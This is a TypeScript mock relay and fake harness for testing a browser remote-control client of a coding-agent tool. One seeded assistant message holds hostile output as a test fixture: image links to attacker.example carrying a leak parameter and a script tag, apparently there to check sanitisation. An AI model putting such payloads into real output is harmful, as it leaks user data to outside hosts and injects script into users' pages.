/**
 * An in-memory relay plus a fake harness, following protocol.md's browser leg.
 * Used by the tests and by `VITE_REMOTE_MOCK=1 npm run dev` until the real relay
 * (amp-api) and harness link exist. Envelopes carry MOCK_SIG instead of an
 * ES256 signature; `mockCrypto` is the matching stand-in for the real WebCrypto
 * signer (webCrypto.ts). Tests of real signatures use src/test/signedHarness.ts.
 *
 * Never imported by production code paths (RemoteProvider loads it only in dev).
 */
import type { RemoteCrypto } from '../crypto'
import { pairingLinkFor } from '../pairingLink'
import { mockDeviceApproval, type MockDeviceScenario } from './mockDeviceApproval'
import type { RemoteDeps } from '../remote-context'
import { RelayError, type EventStreamHandlers, type RelayTransport } from '../transport'
import type {
  AnswerBody, AttachBody, ChatEvent, CommandEnvelope, CommandsBody, HarnessPin, HelloBody, HistoryBody, PromptBody, QuestionItem, QueueItem, RelayFrame, SessionDetail, SessionStatus,
  SessionSummary, SlashBody,
} from '../types'

export const MOCK_SIG = 'mock-signature'
export const MOCK_SESSION_ID = 'rs_MockSessionAAAAAAAAAAA'
// Public keys of the shared test vectors (keys.json harness-1 and device-a; test-only, never real),
// so a pairing link for the mock passes the page's fp(harness_pub) == h check.
export const MOCK_HARNESS_ID = 'KcrmtQDCZstbc69koLwXJWQvwvQbZAufZBMxCffV6DY'
export const MOCK_HARNESS_PUB = 'BFmykUTI3U73uc1ZQmpJ37t0-N5FYstMT3sSLzS42CUH_YHHlRDmGhqKfmLjtRlEqVqBnVfl7ixE0sDuL6h5uo8'
export const MOCK_DEVICE_ID = 'X5Pp2GXb6NEr3Jh05qAy4qnPP9oOBKhSltxS5yIPExs'
export const MOCK_DEVICE_NAME = 'Chrome on macOS'
export const MOCK_DEVICE_PUB = 'BOXV9BkDJ0hi2xzrV6sXLcp_zjyplXQ3P-w2JNb4vdok_OFQPMoA6uNSJ774mnyYxIee90qeY7dDFJWJdgFm_L4'

/**
 * Stand-in for the WebCrypto signer and verifier. `paired: false` behaves like an
 * unpaired browser until a pairing pins the harness.
 */
export function mockCrypto(opts: { paired?: boolean } = {}): RemoteCrypto {
  let paired = opts.paired ?? true
  return {
    harnessPin: async harnessId => paired && harnessId === MOCK_HARNESS_ID
      ? { harness_id: MOCK_HARNESS_ID, harness_pub: MOCK_HARNESS_PUB, host: 'jacobs-mbp', pinned_until_ms: Date.now() + 30 * 86_400_000 }
      : null,
    deviceId: async () => paired ? MOCK_DEVICE_ID : null,
    signCommand: async cmd => ({ ...cmd, sig: MOCK_SIG }),
    verifyEvent: async (env, pin: HarnessPin) => env.sig === MOCK_SIG && pin.harness_id === env.harness_id,
    ensureDevice: async () => ({ device_id: MOCK_DEVICE_ID, device_pub: MOCK_DEVICE_PUB }),
    signPairRequest: async () => MOCK_SIG,
    signDeviceRequest: async () => MOCK_SIG,
    pinHarness: async pin => { paired = true; return pin },
    forgetHarness: async harnessId => { if (harnessId === MOCK_HARNESS_ID) paired = false },
  }
}

type Frame = { event: 'envelope' | 'snapshot' | 'relay'; data: string }
type Listener = (f: Frame) => void

export interface MockRelayOptions {
  /** Delay between the fake harness's streamed events (ms). 0 in tests. */
  stepMs?: number
  /** Seed the buffer with a transcript that uses every ChatEvent type. */
  seed?: boolean
  online?: boolean
  /** Replay a recorded harness feed instead (`at_ms` becomes each envelope's `ts`). */
  stream?: { at_ms: number; event: ChatEvent }[]
  /** Status fields to use instead of the defaults. */
  status?: Partial<SessionStatus>
  /** More sessions for the list (the Sessions page in dev), besides this one. */
  others?: SessionSummary[]
  /** The registration label (12.6, `AMP_HARNESS_LABEL`) in the hello and the session (#6354); unset: none. */
  label?: string
  /**
   * Answer `history` (protocol 6.6) as a harness would from its session file, and advertise it in
   * `hello.ops`. `entries` is the chat from before `/remote` (one array of ChatEvents per saved
   * message, oldest first); the live chat follows it. `pageEntries` is how many entries a page
   * holds. `answer: 'silent'` never answers (the 10 s timer), `'refuse'` refuses every request.
   */
  history?: { entries: ChatEvent[][]; pageEntries?: number; answer?: 'page' | 'silent' | 'refuse' }
  /** Advertise `slash` and send this `commands` event after the hello (5.9.1); `true`: MOCK_COMMANDS. */
  slash?: CommandsBody | boolean
  /**
   * Advertise `attach` and take uploads as a harness would (5.9.5): `started` for a start, nothing for a
   * middle chunk, `done` for the last one; `refuse_start`: refuse every start with this code instead.
   */
  attach?: boolean | { refuse_start?: string }
  /**
   * Rate-limit `attach` chunks as the relay does (section 10, 5.9.5: a token bucket per session, refilled
   * continuously): `true` is the real 300/min with a burst of 20. A chunk over the limit is refused
   * `429 rate_limited` with `retry_after_s`, and is not delivered (not in `received`).
   */
  chunkLimit?: boolean | { perMin: number; burst: number }
  /**
   * Advertise `answer` and send a `questions` snapshot after the hello (5.9.4); `true`: MOCK_QUESTIONS.
   * An answer to an answerable question is acked `done` and the question closes (a fresh snapshot);
   * `fail`: refuse every answer with this code instead (for example `answer_failed`).
   */
  questions?: boolean | { items?: QuestionItem[]; fail?: string }
}

/** Open questions as a harness lists them (5.9.4): a worker's ticket question and a local confirm. */
export const MOCK_QUESTIONS: QuestionItem[] = [
  {
    question_id: 'tq_6252', kind: 'ticket_question', answerable: true, task_id: 6252, title: 'Relay: history page cursor',
    text: 'How much history should "Load older" fetch per tap?',
    options: [
      { label: '50 events', consequence: 'Fast on a phone; long replies may need several taps.' },
      { label: '200 events', consequence: 'Matches the relay ring and the first page on attach.' },
      { label: 'One whole turn', consequence: 'Never cuts a reply in half; pages vary in size.' },
    ],
    recommended: 1, asked_at_ms: Date.now() - 64_000,
  },
  {
    question_id: 'lc_1', kind: 'local_confirm', answerable: false, task_id: null, title: null,
    text: 'The agent is asking to change its own setup. Answer at the laptop.', options: [], recommended: null, asked_at_ms: Date.now() - 20_000,
  },
]

/** A harness's `commands` event (5.9.1, 5.9.3): the remote-safe commands and the local-only names. */
export const MOCK_COMMANDS: CommandsBody = {
  commands: [
    { name: 'compact', usage: '/compact [instructions]', summary: 'Summarise older turns to free up context', args: 'optional' },
    { name: 'model', usage: '/model [provider/model]', summary: 'List the models, or switch this chat\'s model', args: 'optional' },
    { name: 'ticket', usage: '/ticket [id|none]', summary: 'Show, switch or clear the current ticket', args: 'optional' },
    { name: 'plan', usage: '/plan', summary: 'Plan approval state, epics and stories', args: 'none' },
    { name: 'questions', usage: '/questions', summary: 'Open ticket questions', args: 'none' },
    { name: 'usage', usage: '/usage', summary: 'Tokens and cost for this session', args: 'none' },
    { name: 'workers', usage: '/workers', summary: 'The workers panel, as text', args: 'none' },
  ],
  local_only: ['connect', 'remote', 'server', 'config', 'sessions', 'quit', 'exit', 'q', 'open', 'worker', 'close', 'help', '?', 'abort', 'stop'],
}

/** Old turns for the mock's session file: `n` question-and-answer pairs, entry ids `hm_`/`hp_` (6.6.1). */
export function historyEntries(n: number): ChatEvent[][] {
  const out: ChatEvent[][] = []
  for (let i = 0; i < n; i++) {
    const u = out.length
    out.push([{ type: 'user_message', prompt_id: `hp_${u}`, text: `Earlier question ${i + 1}`, origin: 'local', device_id: null, device_name: null }])
    const a = out.length
    out.push([
      { type: 'message_start', message_id: `hm_${a}`, model: 'claude-opus-5-5', provider: 'anthropic' },
      { type: 'text_delta', message_id: `hm_${a}`, delta: `Earlier answer ${i + 1}.` },
      { type: 'message_end', message_id: `hm_${a}`, stop_reason: 'end_turn', error: null, model: 'claude-opus-5-5', provider: 'anthropic',
        usage: { input_tokens: 800, output_tokens: 30, cache_read_tokens: 0, cache_write_tokens: 0, cost_usd_micros: 2_000 } },
    ])
  }
  return out
}

const baseStatus = (): SessionStatus => ({
  model: 'anthropic/claude-opus-5-5', busy: false, context_pct: 37, cost_usd_micros: 1_834_200,
  project: { id: 2, name: 'AMP' }, ticket_id: 2372, branch: 'remote-m1-2372', queue_len: 0, workers_running: 1,
  devices: [{ device_id: MOCK_DEVICE_ID, name: MOCK_DEVICE_NAME }],
})

/** A transcript touching every ChatEvent type (protocol 6.4), including hostile model output. */
export function seedChatEvents(): ChatEvent[] {
  return [
    { type: 'user_message', prompt_id: 'p_1', text: 'run the tests and tell me what fails', origin: 'local', device_id: null, device_name: null },
    { type: 'run_start', run_id: 'run_1', prompt_id: 'p_1' },
    { type: 'message_start', message_id: 'msg_1', model: 'claude-opus-5-5', provider: 'anthropic' },
    { type: 'thinking_delta', message_id: 'msg_1', delta: 'The user wants the test suite run. Start with amp-core.' },
    { type: 'text_delta', message_id: 'msg_1', delta: 'Running the **amp-core** tests first.' },
    { type: 'tool_start', message_id: 'msg_1', tool_call_id: 'call_1', name: 'bash', arguments_json: '{"command":"cargo test -p amp-core","timeout":90}', truncated: false },
    { type: 'tool_end', tool_call_id: 'call_1', name: 'bash', is_error: true, text: 'running 214 tests\n'.concat('test ok\n'.repeat(30), 'test feed::replay ... FAILED\n\nfailures: 1'), truncated: true, full_bytes: 182_331 },
    { type: 'message_end', message_id: 'msg_1', stop_reason: 'tool_use', error: null, model: 'claude-opus-5-5', provider: 'anthropic',
      usage: { input_tokens: 12034, output_tokens: 311, cache_read_tokens: 90000, cache_write_tokens: 0, cost_usd_micros: 41250 } },
    { type: 'retry', attempt: 1, max_retries: 3, delay_ms: 2000, error: 'provider overloaded (529)' },
    { type: 'message_start', message_id: 'msg_2', model: 'claude-opus-5-5', provider: 'anthropic' },
    { type: 'text_delta', message_id: 'msg_2', delta: 'One failure in `feed::replay`. See [the CI run](https://github.com/jacobsims214/amp/actions) for details.\n\n' +
      '<img src="https://attacker.example/x.png?leak=1"> ![chart](https://attacker.example/pixel.png) <script>alert(1)</script>' },
    { type: 'message_end', message_id: 'msg_2', stop_reason: 'end_turn', error: null, model: 'claude-opus-5-5', provider: 'anthropic',
      usage: { input_tokens: 13120, output_tokens: 96, cache_read_tokens: 101000, cache_write_tokens: 0, cost_usd_micros: 12010 } },
    { type: 'run_end', run_id: 'run_1', outcome: 'completed', error: null },
    { type: 'notice', level: 'warn', code: 'mcp_hub', text: 'MCP server "context7" reconnected.' },
    { type: 'worker_status', workers: [
      { task_id: 2370, name: 'RC-M1 harness link', role: 'backend', state: 'running', model: 'claude-opus-5-5', started_at_ms: Date.now() - 600_000 },
      { task_id: 2371, name: 'RC-M1 relay routes', role: 'backend', state: 'done', model: null, started_at_ms: null },
    ] },
    { type: 'queue', items: [] },
    // #2388: a compaction that started and finished.
    { type: 'compaction', active: true, manual: false },
    { type: 'compaction', active: false, manual: false },
    { type: 'questions', items: [] },
  ]
}

export class MockRelay {
  readonly sessionId = MOCK_SESSION_ID
  online: boolean
  ended: string | null = null
  private seq = 0
  private buffer: { seq: number; wire: string }[] = []
  private listeners = new Set<Listener>()
  private hello: string | null = null
  private commandsWire: string | null = null
  /** The `commands` the fake harness sends (5.9.1); null: `slash` not advertised. */
  readonly commands: CommandsBody | null
  private status: string | null = null
  private statusBody: SessionStatus = baseStatus()
  private queue: (QueueItem & { text: string })[] = []
  private runTimers: ReturnType<typeof setTimeout>[] = []
  private running: string | null = null
  private promptN = 1
  private runN = 1
  private msgN = 2
  private stepMs: number
  /** Every command the relay received, for tests. */
  readonly received: CommandEnvelope[] = []
  readonly others: SessionSummary[]
  readonly label: string | undefined
  /** Set by revoke-all. */
  revoked = false
  /** The `history` the fake harness answers (6.6); null: not advertised. */
  history: MockRelayOptions['history'] | null
  /** `attach` (5.9.5); null: not advertised. */
  readonly attach: { refuse_start?: string } | null
  /** Uploads by id: bytes received so far, and whether they are whole and unsent. */
  readonly uploads = new Map<string, { name: string; mime: string; size: number; received: number; next: number; ready: boolean }>()
  /** Every chat_event the fake harness sent: the live part of its session file. */
  private liveChat: ChatEvent[] = []
  /** The open questions (5.9.4); null: `answer` not advertised. */
  questions: QuestionItem[] | null
  /** The chunk bucket (`chunkLimit`); null: chunks are never limited. */
  private chunkBucket: { perMs: number; burst: number; tokens: number; at: number } | null = null
  /** How many chunks the chunk limit refused. */
  rateLimited = 0
  private answerFail: string | null = null

  constructor(opts: MockRelayOptions = {}) {
    this.stepMs = opts.stepMs ?? 250
    this.online = opts.online ?? true
    this.others = opts.others ?? []
    this.label = opts.label
    if (opts.status) this.statusBody = { ...this.statusBody, ...opts.status }
    this.history = opts.history ?? null
    this.commands = opts.slash === true ? MOCK_COMMANDS : opts.slash || null
    this.attach = opts.attach === true ? {} : opts.attach || null
    if (opts.chunkLimit) {
      const { perMin, burst } = opts.chunkLimit === true ? { perMin: 300, burst: 20 } : opts.chunkLimit
      this.chunkBucket = { perMs: perMin / 60_000, burst, tokens: burst, at: Date.now() }
    }
    const q = opts.questions
    this.questions = q === true ? MOCK_QUESTIONS.map(x => ({ ...x })) : q ? (q.items ?? MOCK_QUESTIONS).map(x => ({ ...x })) : null
    if (q && q !== true) this.answerFail = q.fail ?? null
    const hello: HelloBody = {
      harness: { harness_id: MOCK_HARNESS_ID, harness_pub: MOCK_HARNESS_PUB, host: 'jacobs-mbp', os: 'macos', version: '0.4.0',
        ...(opts.label !== undefined ? { label: opts.label } : {}) },
      user_id: 1001, ops: ['prompt', 'stop', 'detach', ...(opts.history ? ['history'] : []), ...(this.commands ? ['slash'] : []), ...(this.attach ? ['attach'] : []), ...(this.questions ? ['answer'] : [])],
      started_at_ms: Date.now() - 3_600_000, expires_at_ms: null, idle_timeout_s: null,
      status: this.statusBody,
    }
    this.emit('hello', hello)
    if (this.commands) this.emit('commands', this.commands)
    if (opts.stream) for (const e of opts.stream) this.emit('chat_event', e.event, null, e.at_ms)
    else if (opts.seed) {
      // A little time between the seeded events, so durations read like a real run.
      const t0 = Date.now() - 120_000
      seedChatEvents().forEach((ev, i) => this.emit('chat_event', ev, null, t0 + i * 900))
    }
    if (this.questions) this.chat({ type: 'questions', items: this.questions })
  }

  /** What GET /api/sessions returns. */
  list(): SessionSummary[] {
    const others = this.revoked ? this.others.map(o => o.state === 'ended' ? o : endedCopy(o, 'revoked')) : this.others
    const live = others.filter(o => o.state !== 'ended')
    const ended = others.filter(o => o.state === 'ended')
    const mine: SessionSummary = this.ended ? endedCopy(this.summary(), this.ended) : this.summary()
    // Live first, then the ended ones (protocol 8.3).
    return mine.state === 'ended' ? [...live, mine, ...ended] : [mine, ...live, ...ended]
  }

  /** A replayed feed that stops inside a run: the fake harness counts as busy, so prompts queue. */
  markRunning(run_id: string) { this.running = run_id; this.statusBody = { ...this.statusBody, busy: true } }

  /** POST /api/sessions/revoke-all. */
  revokeAll(): { ended: number; devices_revoked: number } {
    const ended = this.list().filter(s => s.state !== 'ended').length
    this.revoked = true
    if (!this.ended) this.end('revoked')
    return { ended, devices_revoked: 1 }
  }

  summary(): SessionDetail {
    return {
      session_id: this.sessionId, harness_id: MOCK_HARNESS_ID, harness_fp_display: '29CA-E6B5-00C2-66CB', harness_pub: MOCK_HARNESS_PUB,
      host: 'jacobs-mbp', os: 'macos', harness_version: '0.4.0', project: { id: 2, name: 'AMP' }, online: this.online, viewers: this.listeners.size,
      // The relay reports the worker count from the last status (#4898).
      workers_running: this.statusBody.workers_running,
      started_at_ms: Date.now() - 3_600_000, expires_at_ms: null, last_activity_at_ms: Date.now(), protocol_version: 1,
      state: 'active', end_reason: null, ended_at_ms: null, model: this.statusBody.model,
      ticket: this.statusBody.ticket_id == null ? null : { id: this.statusBody.ticket_id, name: this.statusBody.ticket_name ?? null },
      devices: this.statusBody.devices.map(d => ({ ...d, paired_at_ms: Date.now() - 2 * 86_400_000, expires_at_ms: Date.now() + 28 * 86_400_000 })),
      ...(this.label !== undefined ? { label: this.label } : {}),
    }
  }

  /** Builds and publishes a harness event (the wire text a real harness would sign). */
  emit(op: string, body: unknown, device_id: string | null = null, ts = Date.now()): string {
    const env = { v: 1, alg: 'ES256', session_id: this.sessionId, harness_id: MOCK_HARNESS_ID, device_id,
      seq: ++this.seq, ts, nonce: `n${this.seq}`, op, body, sig: MOCK_SIG }
    const wire = JSON.stringify(env)
    if (op === 'hello') this.hello = wire
    if (op === 'status') this.status = wire
    if (op === 'commands') this.commandsWire = wire
    if (op === 'chat_event') this.liveChat.push(body as ChatEvent)
    // A history page is never put in the ring (6.6.6): only the viewers attached now get it.
    if (op !== 'history_page') this.buffer.push({ seq: env.seq, wire })
    this.fan({ event: 'envelope', data: wire })
    return wire
  }

  chat(ev: ChatEvent) { return this.emit('chat_event', ev) }

  /** Sends a raw frame to every viewer (for tests: forged or hostile data). */
  inject(f: Frame) { this.fan(f) }

  setOnline(online: boolean) {
    this.online = online
    if (!online) this.clearRun()
    this.relay({ type: online ? 'online' : 'offline' })
  }

  end(reason: string) {
    this.ended = reason
    this.clearRun()
    this.relay({ type: 'ended', reason })
    this.listeners.clear()
  }

  relay(frame: RelayFrame) { this.fan({ event: 'relay', data: JSON.stringify(frame) }) }

  subscribe(fromSeq: number | null, fn: Listener): () => void {
    fn({ event: 'relay', data: JSON.stringify({ type: 'attached', online: this.online,
      oldest_seq: this.buffer[0]?.seq ?? null, latest_seq: this.buffer.at(-1)?.seq ?? null }) })
    if (this.hello) fn({ event: 'snapshot', data: this.hello })
    if (this.status) fn({ event: 'snapshot', data: this.status })
    if (this.commandsWire) fn({ event: 'snapshot', data: this.commandsWire })
    for (const b of this.buffer) if (fromSeq == null || b.seq >= fromSeq) fn({ event: 'envelope', data: b.wire })
    this.listeners.add(fn)
    return () => { this.listeners.delete(fn) }
  }

  /** POST /api/sessions/:id/commands. */
  receive(env: CommandEnvelope) {
    if (this.ended) throw new RelayError(410, 'session_ended', 'The session has ended.')
    if (!this.online) throw new RelayError(409, 'harness_offline', 'The laptop is offline.')
    if (env.sig !== MOCK_SIG || env.device_id !== MOCK_DEVICE_ID) throw new RelayError(403, 'bad_signature', 'Bad signature.')
    const b = this.chunkBucket
    if (b && env.op === 'attach' && (env.body as AttachBody).phase === 'chunk') {
      const now = Date.now()
      b.tokens = Math.min(b.burst, b.tokens + Math.max(0, now - b.at) * b.perMs)
      b.at = now
      if (b.tokens < 1) {
        this.rateLimited++
        // As the relay's retryAfter(): whole seconds, at least 1.
        throw new RelayError(429, 'rate_limited', 'too many attach commands; wait a moment', Math.max(1, Math.ceil((1 - b.tokens) / b.perMs / 1000)))
      }
      b.tokens -= 1
    }
    this.received.push(env)
    const ref = { device_id: env.device_id, seq: env.seq }
    const ack = (result: 'started' | 'queued' | 'done', prompt_id: string | null, queue_position: number | null) =>
      this.emit('ack', { ref, op: env.op, result, prompt_id, queue_position }, env.device_id)
    // Answer asynchronously, as the real harness does over the relay.
    setTimeout(() => {
      if (env.op === 'prompt') {
        const { text, attachments } = env.body as PromptBody
        if (attachments?.length) {
          if (!this.attach || attachments.some(id => !this.uploads.get(id)?.ready)) {
            this.emit('refused', { ref, op: 'prompt', code: 'unknown_upload', message: 'Not a ready upload.', last_seq: null }, env.device_id)
            return
          }
          for (const id of attachments) this.uploads.delete(id)
        }
        const prompt_id = `p_${++this.promptN}`
        if (this.running) {
          if (this.queue.length >= 5) {
            this.emit('refused', { ref, op: 'prompt', code: 'queue_full', message: 'The follow-up queue is full.', last_seq: null }, env.device_id)
            return
          }
          this.queue.push({ prompt_id, origin: 'remote', device_id: env.device_id, preview: text.slice(0, 80), text })
          ack('queued', prompt_id, this.queue.length)
          this.publishQueue()
        } else {
          ack('started', prompt_id, null)
          this.startRun(prompt_id, text, env.device_id)
        }
      } else if (env.op === 'stop') {
        ack('done', null, null)
        const wasRunning = this.running
        this.clearRun()
        this.queue = []
        this.publishQueue()
        this.chat({ type: 'notice', level: 'info', code: 'stopped', text: 'Stopped.' })
        if (wasRunning) this.chat({ type: 'run_end', run_id: wasRunning, outcome: 'aborted', error: null })
        this.setBusy(false)
      } else if (env.op === 'slash' && this.commands) {
        this.answerSlash(env, env.body as SlashBody)
      } else if (env.op === 'answer' && this.questions) {
        this.answerQuestion(env, env.body as AnswerBody)
      } else if (env.op === 'attach' && this.attach) {
        this.answerAttach(env, env.body as AttachBody)
      } else if (env.op === 'history' && this.history) {
        this.answerHistory(env, env.body as HistoryBody)
      } else if (env.op === 'detach') {
        ack('done', null, null)
        this.emit('bye', { reason: 'detached' })
      }
    }, 0)
  }

  /** 5.9.4: the checks and refusals the harness makes, then `done` and a snapshot without the question. */
  private answerQuestion(env: CommandEnvelope, body: AnswerBody) {
    const ref = { device_id: env.device_id, seq: env.seq }
    const refuse = (code: string, message: string) => this.emit('refused', { ref, op: 'answer', code, message, last_seq: null }, env.device_id)
    const q = this.questions!.find(x => x.question_id === body.question_id)
    if (!q) return refuse('unknown_question', 'No open question has that id.')
    if (!q.answerable) return refuse('local_only', 'Answer this one at the laptop.')
    if ((body.option === null && body.text === null) || (body.option !== null && (body.option < 0 || body.option >= q.options.length))) {
      return refuse('invalid_body', 'Bad answer.')
    }
    if (this.answerFail) return refuse(this.answerFail, 'AMP refused the answer.')
    this.emit('ack', { ref, op: 'answer', result: 'done', prompt_id: null, queue_position: null }, env.device_id)
    this.questions = this.questions!.filter(x => x !== q)
    this.chat({ type: 'questions', items: this.questions })
  }

  /** 5.9.5, roughly as the harness does (the hash isn't checked: the mock keeps no bytes). */
  private answerAttach(env: CommandEnvelope, body: AttachBody) {
    const ref = { device_id: env.device_id, seq: env.seq }
    const refuse = (code: string, message: string) => this.emit('refused', { ref, op: 'attach', code, message, last_seq: null }, env.device_id)
    const ack = () => this.emit('ack', { ref, op: 'attach', result: body.phase === 'start' ? 'started' : 'done', prompt_id: null, queue_position: null }, env.device_id)
    if (body.phase === 'start') {
      if (this.attach!.refuse_start) return refuse(this.attach!.refuse_start, 'Refused by the mock.')
      if (body.size > 10_485_760) return refuse('upload_too_large', 'Files are 10 MiB at most.')
      this.uploads.set(body.upload_id, { name: body.name, mime: body.mime, size: body.size, received: 0, next: 0, ready: false })
      return ack()
    }
    if (body.phase === 'cancel') { this.uploads.delete(body.upload_id); return ack() }
    const u = this.uploads.get(body.upload_id)
    if (!u || u.ready) return refuse('unknown_upload', 'No such upload.')
    if (body.index !== u.next) { this.uploads.delete(body.upload_id); return refuse('bad_chunk', 'Out of order.') }
    u.next++
    u.received += Math.floor(body.data.length * 3 / 4)
    if (u.received >= u.size) { u.ready = true; ack() }
  }

  /** 5.9.2, roughly as the harness does: refuses what isn't listed, `busy` for an idle-only command
   *  mid-run, `started` for compact (then the compaction events), `done` with `output` for the rest. */
  private answerSlash(env: CommandEnvelope, body: SlashBody) {
    const ref = { device_id: env.device_id, seq: env.seq }
    const refuse = (code: string, message: string) => this.emit('refused', { ref, op: 'slash', code, message, last_seq: null }, env.device_id)
    const ack = (result: 'started' | 'done', output: string | null) =>
      this.emit('ack', { ref, op: 'slash', result, prompt_id: null, queue_position: null, output }, env.device_id)
    const { name, args } = body
    if (this.commands!.local_only.includes(name)) return refuse('local_only', `/${name} works only at the laptop.`)
    if (!this.commands!.commands.some(c => c.name === name)) return refuse('unknown_command', `Unknown command /${name}.`)
    const idleOnly = name === 'compact' || (name === 'model' && args != null)
    if (idleOnly && this.running) return refuse('busy', 'A run is in progress.')
    this.chat({ type: 'notice', level: 'info', code: 'remote_slash', text: `/${name}${args ? ` ${args.slice(0, 80)}` : ''} (from ${MOCK_DEVICE_NAME})` })
    const s = this.statusBody
    switch (name) {
      case 'compact':
        ack('started', null)
        this.chat({ type: 'compaction', active: true, manual: true })
        this.runTimers.push(setTimeout(() => this.chat({ type: 'compaction', active: false, manual: true }), this.stepMs * 8))
        return
      case 'usage':
        return ack('done', `Session usage\n  input        48,210 tokens\n  output        6,904 tokens\n  cache read  212,330 tokens\n  cost         $${((s.cost_usd_micros ?? 0) / 1e6).toFixed(2)}\n  context      ${s.context_pct ?? 0}% (auto-compacts at 85%)`)
      case 'model':
        if (args) {
          this.statusBody = { ...s, model: args }
          this.emit('status', this.statusBody)
          return ack('done', `Model set to ${args} for this chat.`)
        }
        return ack('done', `Models for this chat (current: ${s.model ?? 'none'})\n  anthropic/claude-opus-5-5\n  anthropic/claude-sonnet-5\n  openai/gpt-5.5`)
      case 'ticket':
        if (args === 'none') { this.statusBody = { ...s, ticket_id: null, ticket_name: null }; this.emit('status', this.statusBody); return ack('done', 'Ticket cleared.') }
        if (args) return ack('done', `Ticket #${args} not found in project ${s.project?.name ?? '?'}.`)
        return ack('done', s.ticket_id != null ? `Current ticket: #${s.ticket_id} ${s.ticket_name ?? ''}`.trim() : 'No current ticket.')
      default:
        return ack('done', `/${name}: nothing to show in the mock.`)
    }
  }

  /** 6.6.4/6.6.5: the latest page is the newest `pageEntries` file entries plus the live chat; older
   *  pages step back through the file. Cursors are `e_<index of the page's first entry>`. */
  private answerHistory(env: CommandEnvelope, body: HistoryBody) {
    const h = this.history!
    const ref = { device_id: env.device_id, seq: env.seq }
    if (h.answer === 'silent') return
    if (h.answer === 'refuse') {
      this.emit('refused', { ref, op: 'history', code: 'history_unavailable', message: 'The session file can\'t be read.', last_seq: null }, env.device_id)
      return
    }
    const per = h.pageEntries ?? 3
    let end = h.entries.length
    if (body.before !== null) {
      const m = /^e_(\d+)$/.exec(body.before)
      if (!m || Number(m[1]) > h.entries.length) {
        this.emit('refused', { ref, op: 'history', code: 'bad_cursor', message: 'Unknown cursor.', last_seq: null }, env.device_id)
        return
      }
      end = Number(m[1])
    }
    const start = Math.max(0, end - per)
    const picked = h.entries.slice(start, end)
    const events = [...picked.flat(), ...(body.before === null ? this.liveChat : [])]
    const cursor = start > 0 ? `e_${start}` : null
    this.emit('history_page', {
      ref, before: body.before, through_seq: body.before === null ? this.seq : null, events, cursor, start_reached: cursor === null,
      entries: picked.length, truncated: false,
    }, env.device_id)
  }

  private publishQueue() {
    this.chat({ type: 'queue', items: this.queue.map(({ text: _t, ...q }) => { void _t; return q }) })
  }

  private setBusy(busy: boolean) {
    this.statusBody = { ...this.statusBody, busy, queue_len: this.queue.length }
    this.emit('status', this.statusBody)
  }

  private clearRun() {
    for (const t of this.runTimers) clearTimeout(t)
    this.runTimers = []
    this.running = null
  }

  private startRun(prompt_id: string, text: string, device_id: string | null) {
    const run_id = `run_${++this.runN}`
    const message_id = `msg_${++this.msgN}`
    this.running = run_id
    this.chat({ type: 'user_message', prompt_id, text, origin: 'remote', device_id, device_name: MOCK_DEVICE_NAME })
    this.chat({ type: 'run_start', run_id, prompt_id })
    this.setBusy(true)
    const steps: ChatEvent[] = [
      { type: 'message_start', message_id, model: 'claude-opus-5-5', provider: 'anthropic' },
      { type: 'thinking_delta', message_id, delta: 'Reading the request. ' },
      { type: 'text_delta', message_id, delta: 'On it. ' },
      { type: 'tool_start', message_id, tool_call_id: `call_${message_id}`, name: 'read', arguments_json: '{"path":"v2/ui/src/App.tsx"}', truncated: false },
      { type: 'tool_end', tool_call_id: `call_${message_id}`, name: 'read', is_error: false, text: 'import { BrowserRouter } from \'react-router-dom\'\n…', truncated: false, full_bytes: 2812 },
      { type: 'text_delta', message_id, delta: `You said: "${text.slice(0, 60)}". Done.` },
      { type: 'message_end', message_id, stop_reason: 'end_turn', error: null, model: 'claude-opus-5-5', provider: 'anthropic',
        usage: { input_tokens: 900, output_tokens: 40, cache_read_tokens: 0, cache_write_tokens: 0, cost_usd_micros: 3100 } },
      { type: 'run_end', run_id, outcome: 'completed', error: null },
    ]
    steps.forEach((ev, i) => {
      this.runTimers.push(setTimeout(() => {
        this.chat(ev)
        if (ev.type === 'run_end') {
          this.running = null
          this.setBusy(false)
          const next = this.queue.shift()
          if (next) { this.publishQueue(); this.startRun(next.prompt_id, next.text, next.device_id) }
        }
      }, this.stepMs * (i + 1)))
    })
  }

  private fan(f: Frame) { for (const l of this.listeners) l(f) }
}

/** A session as GET /api/sessions lists it once it has ended. */
function endedCopy(s: SessionSummary, reason: string): SessionSummary {
  const out: SessionSummary & { harness_pub?: string } = { ...s, state: 'ended', end_reason: reason, ended_at_ms: Date.now(), online: false, viewers: 0 }
  delete out.harness_pub // the list never carries the key
  return out
}

/** A RelayTransport over a MockRelay (no HTTP at all). */
export function mockTransport(relay: MockRelay): RelayTransport {
  const check = (id: string) => { if (id !== relay.sessionId) throw new RelayError(404, 'not_found', 'No such session.') }
  return {
    listSessions: async () => relay.list(),
    revokeAll: async () => relay.revokeAll(),
    getSession: async id => {
      check(id)
      if (relay.ended) throw new RelayError(410, 'session_ended', 'The session has ended.')
      return relay.summary()
    },
    openEvents(id, fromSeq, h: EventStreamHandlers) {
      let closed = false
      let unsub = () => {}
      queueMicrotask(() => {
        if (closed) return
        if (id !== relay.sessionId) { h.onClose(new RelayError(404, 'not_found', 'No such session.')); return }
        h.onOpen()
        unsub = relay.subscribe(fromSeq, f => {
          if (closed) return
          h.onActivity()
          if (f.event === 'envelope') h.onEnvelope(f.data)
          else if (f.event === 'snapshot') h.onSnapshot(f.data)
          else h.onRelay(JSON.parse(f.data) as RelayFrame)
        })
      })
      return () => { closed = true; unsub() }
    },
    postCommand: async (id, env) => { check(id); relay.receive(env) },
    disconnect: async id => {
      const other = relay.others.findIndex(o => o.session_id === id && o.state !== 'ended')
      if (other >= 0) { relay.others[other] = endedCopy(relay.others[other], 'disconnected'); return }
      check(id); relay.end('disconnected')
    },
    sessionByHarness: async harnessId => {
      if (harnessId !== MOCK_HARNESS_ID || relay.ended) throw new RelayError(404, 'not_found', 'No live session for that agent.')
      return relay.sessionId
    },
    pair: async (id, msg) => {
      check(id)
      // The mock laptop says yes after a few seconds, long enough to see the code.
      setTimeout(() => relay.emit('pair_result', { pairing_id: msg.request.pairing_id, result: 'accepted', code: null, tries_left: null,
        pinned_until_ms: Date.now() + 30 * 86_400_000 }, msg.request.device_id), 4_000)
      return { expires_at_ms: Date.now() + 300_000 }
    },
  }
}

/**
 * Dev wiring for `VITE_REMOTE_MOCK=1`: a seeded session at /sessions/rs_MockSessionAAAAAAAAAAA.
 * Opened with a pairing link (`#p=<any 32 bytes b64u>&h=<MOCK_HARNESS_ID>`) it starts unpaired
 * and shows the pairing screen; the mock laptop accepts after 4 s.
